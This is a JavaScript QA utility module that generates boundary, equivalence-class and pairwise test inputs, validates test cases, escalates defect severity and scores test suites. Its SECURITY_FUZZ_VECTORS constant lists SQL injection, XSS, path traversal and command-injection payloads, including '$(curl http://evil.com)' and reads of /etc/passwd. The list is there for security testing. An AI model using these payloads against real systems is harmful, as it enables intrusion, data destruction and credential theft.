/**
 * constraints/qa.solver.js
 *
 * Deterministic, LLM-free constraint solver and combinatorial test generator.
 *
 * Algorithms implemented:
 *   - Boundary Value Analysis (BVA): 6 boundary points per numeric parameter
 *   - Equivalence Class Partitioning (ECP): valid/invalid class generation
 *   - Pairwise (2-way) Combinatorial Testing (simplified IPOG algorithm)
 *   - Security Fuzzing Constraint Vectors (OWASP input payloads)
 *   - Test Suite Completeness Scoring
 *   - Test Case Structural Validation
 *   - Defect Severity Escalation Rules
 */

/* ── BVA: Boundary Value Analysis ─────────────────────────────────────────── */

/**
 * Generates BVA test inputs for numeric parameters.
 * Returns 6 distinct boundary points that guarantee edge case coverage.
 *
 * @param {number} min  - Minimum valid value
 * @param {number} max  - Maximum valid value
 * @param {number} step - Step granularity (default 1)
 */
export function bvaNumeric(min, max, step = 1) {
  return [
    { value: min - step,        label: "below-min (invalid)",   class: "invalid" },
    { value: min,               label: "min (boundary)",         class: "valid"   },
    { value: min + step,        label: "just-above-min",         class: "valid"   },
    { value: Math.floor((min + max) / 2), label: "nominal",      class: "valid"   },
    { value: max - step,        label: "just-below-max",         class: "valid"   },
    { value: max,               label: "max (boundary)",         class: "valid"   },
    { value: max + step,        label: "above-max (invalid)",    class: "invalid" },
  ];
}

/**
 * Generates BVA test inputs for string-length parameters.
 *
 * @param {number} minLen - Minimum allowed length
 * @param {number} maxLen - Maximum allowed length
 */
export function bvaString(minLen, maxLen) {
  return [
    { value: "",                             label: "empty string (invalid)", class: "invalid" },
    { value: " ".repeat(minLen > 0 ? 1 : 0), label: "whitespace only",       class: "invalid" },
    { value: "a".repeat(Math.max(0, minLen - 1)), label: "below-min-length", class: "invalid" },
    { value: "a".repeat(minLen),             label: "min-length (boundary)",  class: "valid"   },
    { value: "a".repeat(Math.floor((minLen + maxLen) / 2)), label: "nominal", class: "valid"   },
    { value: "a".repeat(maxLen),             label: "max-length (boundary)",  class: "valid"   },
    { value: "a".repeat(maxLen + 1),         label: "above-max-length",       class: "invalid" },
  ];
}

/* ── ECP: Equivalence Class Partitioning ─────────────────────────────────── */

/**
 * Returns predefined equivalence class partitions for common parameter types.
 * These cover the partitions that distinguish clearly between valid/invalid classes.
 */
export function ecpPartitions(paramType) {
  const commonInvalid = [
    { value: null,               label: "null",              class: "invalid" },
    { value: undefined,          label: "undefined",         class: "invalid" },
    { value: NaN,                label: "NaN",               class: "invalid" },
    { value: Infinity,           label: "Infinity",          class: "invalid" },
    { value: -Infinity,          label: "-Infinity",         class: "invalid" },
  ];

  const typePartitions = {
    string: [
      { value: "valid_value",      label: "nominal string",              class: "valid"   },
      { value: "",                 label: "empty string",                class: "invalid" },
      { value: "   ",              label: "whitespace only",             class: "invalid" },
      { value: "a".repeat(65536), label: "max-length overflow",          class: "invalid" },
      { value: "\u0000",           label: "null byte",                   class: "invalid" },
      { value: "𝓣𝓮𝓼𝓽",            label: "unicode supplementary chars", class: "valid"   },
      { value: "\u200B\u200C",     label: "zero-width chars",            class: "invalid" },
      ...commonInvalid,
    ],
    integer: [
      { value: 1,                  label: "positive",                    class: "valid"   },
      { value: 0,                  label: "zero",                        class: "valid"   },
      { value: -1,                 label: "negative",                    class: "invalid" },
      { value: 2147483647,         label: "INT32_MAX",                   class: "edge"    },
      { value: 2147483648,         label: "INT32_MAX + 1 (overflow)",    class: "invalid" },
      { value: Number.MAX_SAFE_INTEGER, label: "MAX_SAFE_INTEGER",       class: "edge"    },
      { value: 1.5,                label: "float passed as integer",     class: "invalid" },
      ...commonInvalid,
    ],
    email: [
      { value: "user@example.com",     label: "valid email",             class: "valid"   },
      { value: "user@",                label: "missing domain",          class: "invalid" },
      { value: "@example.com",         label: "missing local part",      class: "invalid" },
      { value: "user@.com",            label: "leading dot in domain",   class: "invalid" },
      { value: "user name@example.com",label: "space in local part",     class: "invalid" },
      { value: "a@b.c",               label: "minimal valid",            class: "valid"   },
      { value: "x".repeat(255) + "@example.com", label: "oversized local", class: "invalid" },
      ...commonInvalid,
    ],
    url: [
      { value: "https://example.com",  label: "valid HTTPS URL",         class: "valid"   },
      { value: "http://example.com",   label: "valid HTTP URL",          class: "valid"   },
      { value: "ftp://example.com",    label: "unsupported scheme",      class: "invalid" },
      { value: "//example.com",        label: "protocol-relative URL",   class: "edge"    },
      { value: "javascript:alert(1)",  label: "javascript: scheme XSS",  class: "invalid" },
      { value: "example.com",          label: "missing scheme",          class: "invalid" },
      ...commonInvalid,
    ],
    boolean: [
      { value: true,    label: "true",                class: "valid"   },
      { value: false,   label: "false",               class: "valid"   },
      { value: "true",  label: '"true" string',       class: "edge"    },
      { value: 1,       label: "1 (truthy integer)",  class: "edge"    },
      { value: 0,       label: "0 (falsy integer)",   class: "edge"    },
      { value: "yes",   label: '"yes" string',        class: "invalid" },
      ...commonInvalid,
    ],
    uuid: [
      { value: "550e8400-e29b-41d4-a716-446655440000", label: "valid UUID v4",   class: "valid"   },
      { value: "not-a-uuid",                           label: "invalid UUID",    class: "invalid" },
      { value: "00000000-0000-0000-0000-000000000000", label: "nil UUID",        class: "edge"    },
      { value: "FFFFFFFF-FFFF-FFFF-FFFF-FFFFFFFFFFFF", label: "max UUID",        class: "edge"    },
      { value: "550e8400e29b41d4a716446655440000",      label: "UUID without dashes", class: "invalid"},
      ...commonInvalid,
    ],
  };

  return typePartitions[paramType] || typePartitions.string;
}

/* ── Security Fuzzing Payloads (OWASP Top 10 relevant) ───────────────────── */

export const SECURITY_FUZZ_VECTORS = {
  sql_injection: [
    "' OR '1'='1",
    "'; DROP TABLE users; --",
    "1 UNION SELECT null, username, password FROM users --",
    "admin' --",
    "1' AND SLEEP(5) --",
    "' OR 1=1; EXEC xp_cmdshell('dir'); --",
  ],
  xss: [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(document.cookie)",
    "<svg onload=alert(1)>",
    "'\"><script>alert(1)</script>",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
  ],
  path_traversal: [
    "../../../etc/passwd",
    "..\\..\\..\\windows\\system32\\cmd.exe",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
  ],
  command_injection: [
    "; ls -la",
    "| cat /etc/passwd",
    "`whoami`",
    "$(curl http://evil.com)",
    "&& net user",
  ],
  json_bombs: [
    '{"a":{"a":{"a":{"a":{"a":{"a":{"a":{"a":{}}}}}}}}}',  // deep nesting
    `{"items":${JSON.stringify(Array(10000).fill(1))}}`,    // large array
  ],
};

/* ── Pairwise (2-way) Combinatorial Generator ─────────────────────────────── */

/**
 * Generates all 2-way pairwise combinations of the given parameter arrays.
 * This ensures every pair of parameters has at least one test covering
 * each combination of their values (Allen's IPOG algorithm — simplified).
 *
 * @param {Record<string, Array>} paramValueMap - { paramName: [v1, v2, ...] }
 * @returns {Array<Record<string, any>>} - test cases
 */
export function generatePairwise(paramValueMap) {
  const params  = Object.keys(paramValueMap);
  const values  = params.map(p => paramValueMap[p]);
  const testCases = [];
  const covered = new Set();

  for (let i = 0; i < params.length; i++) {
    for (let j = i + 1; j < params.length; j++) {
      for (const vi of values[i]) {
        for (const vj of values[j]) {
          const pairKey = `${i}:${vi?.value ?? vi}|${j}:${vj?.value ?? vj}`;
          if (covered.has(pairKey)) continue;
          covered.add(pairKey);

          const tc = {};
          tc[params[i]] = vi;
          tc[params[j]] = vj;
          // Fill remaining params with first valid value
          for (let k = 0; k < params.length; k++) {
            if (k !== i && k !== j) {
              tc[params[k]] = values[k].find(v => v.class === "valid") || values[k][0];
            }
          }
          testCases.push(tc);
        }
      }
    }
  }

  return testCases;
}

/* ── Test Case Structural Validator ──────────────────────────────────────── */

/**
 * Validates test case objects against the required structural schema.
 * Returns an array of violations for any test case that doesn't comply.
 */
export function validateTestCases(testCases) {
  const violations = [];
  const VALID_PRIORITIES  = new Set(["P0", "P1", "P2", "P3"]);
  const VALID_CATEGORIES  = new Set(["Functional", "Integration", "E2E", "Security", "Performance", "Regression", "Smoke", "UAT"]);
  const VALID_STATUSES    = new Set(["Pending", "Passed", "Failed", "Blocked", "Draft", "Skipped"]);
  const VALID_RISKS       = new Set(["High", "Medium", "Low"]);

  const codeSeen = new Map();

  for (let idx = 0; idx < testCases.length; idx++) {
    const tc = testCases[idx];
    const ref = tc.code || `Index[${idx}]`;

    // Required fields
    const required = ["title", "category", "priority", "steps", "expected_result"];
    for (const field of required) {
      if (!tc[field] || (Array.isArray(tc[field]) && tc[field].length === 0)) {
        violations.push({
          rule: "QA-001",
          severity: "HIGH",
          testCase: ref,
          message: `Test case "${ref}" is missing required field "${field}". Incomplete test cases cannot be executed reliably.`,
          fix: `Add a concrete "${field}" value to test case "${ref}".`,
        });
      }
    }

    // Priority validation
    if (tc.priority && !VALID_PRIORITIES.has(tc.priority)) {
      violations.push({
        rule: "QA-002",
        severity: "MEDIUM",
        testCase: ref,
        message: `Test case "${ref}" has invalid priority "${tc.priority}". Valid values: ${[...VALID_PRIORITIES].join(", ")}.`,
        fix: `Set priority to one of: P0 (critical), P1 (high), P2 (medium), P3 (low).`,
      });
    }

    // Category validation
    if (tc.category && !VALID_CATEGORIES.has(tc.category)) {
      violations.push({
        rule: "QA-003",
        severity: "LOW",
        testCase: ref,
        message: `Test case "${ref}" has non-standard category "${tc.category}".`,
        fix: `Use a standard category: ${[...VALID_CATEGORIES].join(", ")}.`,
      });
    }

    // Status validation
    if (tc.status && !VALID_STATUSES.has(tc.status)) {
      violations.push({
        rule: "QA-004",
        severity: "MEDIUM",
        testCase: ref,
        message: `Test case "${ref}" has invalid status "${tc.status}".`,
        fix: `Set status to one of: ${[...VALID_STATUSES].join(", ")}.`,
      });
    }

    // Risk validation
    if (tc.risk && !VALID_RISKS.has(tc.risk)) {
      violations.push({
        rule: "QA-005",
        severity: "LOW",
        testCase: ref,
        message: `Test case "${ref}" has invalid risk level "${tc.risk}". Valid: High, Medium, Low.`,
        fix: `Correct the risk field to High, Medium, or Low.`,
      });
    }

    // Steps must be an array with at least 1 step
    if (Array.isArray(tc.steps) && tc.steps.length === 0) {
      violations.push({
        rule: "QA-006",
        severity: "HIGH",
        testCase: ref,
        message: `Test case "${ref}" has an empty steps array. A test with no steps cannot be executed.`,
        fix: `Add at least one concrete test step describing the action to be performed.`,
      });
    }

    // Duplicate code detection
    if (tc.code) {
      if (codeSeen.has(tc.code)) {
        violations.push({
          rule: "QA-007",
          severity: "CRITICAL",
          testCase: ref,
          message: `Duplicate test case code "${tc.code}" detected. Each test case must have a unique identifier.`,
          fix: `Assign a unique code to the duplicate test case (e.g., TC-${String(idx + 1).padStart(3, "0")}).`,
        });
      } else {
        codeSeen.set(tc.code, idx);
      }
    }

    // Title quality check
    if (tc.title && tc.title.length < 10) {
      violations.push({
        rule: "QA-008",
        severity: "LOW",
        testCase: ref,
        message: `Test case "${ref}" has an insufficiently descriptive title: "${tc.title}" (< 10 chars). Short titles lack context for testers.`,
        fix: `Rewrite the title as a clear action+assertion (e.g., "Verify that login fails when password is incorrect").`,
      });
    }
  }

  return violations;
}

/* ── Defect Severity Escalation ──────────────────────────────────────────── */

const SEVERITY_LEVELS = { critical: 4, high: 3, medium: 2, low: 1 };

/**
 * Applies deterministic escalation rules to defects.
 * Returns defects with corrected/escalated severity and a list of changes made.
 */
export function escalateDefects(defects) {
  const changes = [];

  for (const d of defects) {
    const original = d.severity;

    // Escalation Rule 1: Security-related title keywords → always "critical"
    const isSecurity = /\b(sql.?injection|xss|csrf|auth|unauthorized|token|privilege|bypass)\b/i.test(d.title || "");
    if (isSecurity && SEVERITY_LEVELS[original] < SEVERITY_LEVELS.critical) {
      d.severity = "critical";
      changes.push({
        defect: d.code || d.id,
        from: original,
        to: "critical",
        reason: "RULE-D001: Security-related defect title keywords mandate Critical severity.",
      });
    }

    // Escalation Rule 2: Data loss keywords → at least "high"
    const isDataLoss = /\b(data.?loss|corrupt|wipe|delete|overwrite|truncate)\b/i.test(d.title || "");
    if (isDataLoss && SEVERITY_LEVELS[d.severity] < SEVERITY_LEVELS.high) {
      d.severity = "high";
      changes.push({
        defect: d.code || d.id,
        from: original,
        to: "high",
        reason: "RULE-D002: Data loss/corruption defect keywords mandate at least High severity.",
      });
    }

    // Escalation Rule 3: Production-affecting bugs must be at least "high"
    if ((d.env === "production" || d.env === "prod") && SEVERITY_LEVELS[d.severity] < SEVERITY_LEVELS.high) {
      d.severity = "high";
      changes.push({
        defect: d.code || d.id,
        from: original,
        to: "high",
        reason: "RULE-D003: Defects affecting the production environment are escalated to at least High.",
      });
    }
  }

  return { defects, escalations: changes };
}

/* ── Test Suite Completeness Scoring ─────────────────────────────────────── */

/**
 * Scores a test suite on several coverage dimensions.
 * Returns a score 0-100 and a breakdown per dimension.
 */
export function scoreTestSuite(testCases, defects = []) {
  const total = testCases.length;
  if (total === 0) return { score: 0, breakdown: { reason: "No test cases defined." } };

  const automated  = testCases.filter(t => t.automated === 1 || t.automated === true).length;
  const hasP0      = testCases.some(t => t.priority === "P0");
  const hasSecurity = testCases.some(t => t.category === "Security");
  const hasRegression = testCases.some(t => t.category === "Regression");
  const hasE2E     = testCases.some(t => t.category === "E2E");
  const hasSmoke   = testCases.some(t => t.category === "Smoke");
  const passRate   = testCases.length > 0
    ? testCases.filter(t => t.status === "Passed").length / testCases.length
    : 0;
  const openCritical = defects.filter(d => d.severity === "critical" && d.status === "open").length;

  const automationRatio  = automated / total;
  const categoryDiversity = [hasP0, hasSecurity, hasRegression, hasE2E, hasSmoke].filter(Boolean).length;

  // Weighted scoring
  let score = 0;
  score += automationRatio    * 30;   // Automation coverage (max 30)
  score += categoryDiversity  * 8;    // Category diversity (max 40 for 5 categories)
  score += passRate           * 20;   // Pass rate (max 20)
  score += (total >= 10 ? 10 : total); // Minimum test count bonus (max 10)
  score -= openCritical       * 5;    // Deduct 5 per open critical defect (max -∞)
  score  = Math.max(0, Math.min(100, Math.round(score)));

  return {
    score,
    breakdown: {
      automationPct: Math.round(automationRatio * 100),
      categoryDiversity: `${categoryDiversity}/5 categories covered`,
      passRate:     Math.round(passRate * 100),
      total,
      openCriticalDefects: openCritical,
    },
  };
}

/* ── Main Solver ──────────────────────────────────────────────────────────── */

/**
 * Runs all QA constraint checks deterministically.
 */
export function solveQA(workspace) {
  const { testCases = [], defects = [], testRuns = [] } = workspace;

  const tcViolations   = validateTestCases(testCases);
  const { defects: escalatedDefects, escalations } = escalateDefects([...defects]);
  const suiteScore     = scoreTestSuite(testCases, escalatedDefects);

  const violations = tcViolations.filter(v => ["CRITICAL","HIGH"].includes(v.severity));
  const warnings   = tcViolations.filter(v => ["MEDIUM","LOW"].includes(v.severity));

  // Add escalation alerts as warnings
  for (const esc of escalations) {
    warnings.push({
      rule: "QA-ESC",
      severity: "HIGH",
      testCase: esc.defect,
      message: `Defect ${esc.defect} severity escalated from "${esc.from}" to "${esc.to}": ${esc.reason}`,
      fix: "Review and confirm the escalated severity is correct.",
    });
  }

  /* ── Coverage Gaps ───────────────────────────────────────────────────────── */
  const suggestions = [];
  const hasSecurityTests = testCases.some(t => t.category === "Security");
  if (!hasSecurityTests) {
    suggestions.push({
      rule: "QA-COV-001",
      message: "No Security test cases found. The test suite lacks OWASP input fuzzing (SQL injection, XSS, path traversal) coverage.",
      fix: "Add Security category test cases covering at minimum: SQL injection, XSS, broken auth, and sensitive data exposure.",
    });
  }

  const hasPerformanceTests = testCases.some(t => t.category === "Performance");
  if (!hasPerformanceTests) {
    suggestions.push({
      rule: "QA-COV-002",
      message: "No Performance test cases found. Load, stress, and spike test coverage is missing.",
      fix: "Add Performance test cases covering load (normal peak), stress (2× peak), and spike (10× burst) scenarios.",
    });
  }

  const totalPassed = testRuns.reduce((a, r) => a + (r.passed_count || 0), 0);
  const totalFailed = testRuns.reduce((a, r) => a + (r.failed_count || 0), 0);
  const runPassRate = (totalPassed + totalFailed) > 0
    ? totalPassed / (totalPassed + totalFailed)
    : null;

  return {
    ok: violations.length === 0,
    violations,
    warnings,
    suggestions,
    suiteScore,
    escalations,
    metrics: {
      total:          testCases.length,
      automated:      testCases.filter(t => t.automated === 1 || t.automated === true).length,
      defects:        escalatedDefects.length,
      openCritical:   escalatedDefects.filter(d => d.severity === "critical" && d.status === "open").length,
      runPassRate:    runPassRate !== null ? parseFloat((runPassRate * 100).toFixed(1)) : null,
      suiteSCore:     suiteScore.score,
      criticalCount:  violations.filter(v => v.severity === "CRITICAL").length,
      highCount:      violations.filter(v => v.severity === "HIGH").length,
      warningCount:   warnings.length,
    },
    solver: "qa-constraint-engine-v1",
  };
}

export { solveQA as solveQa };
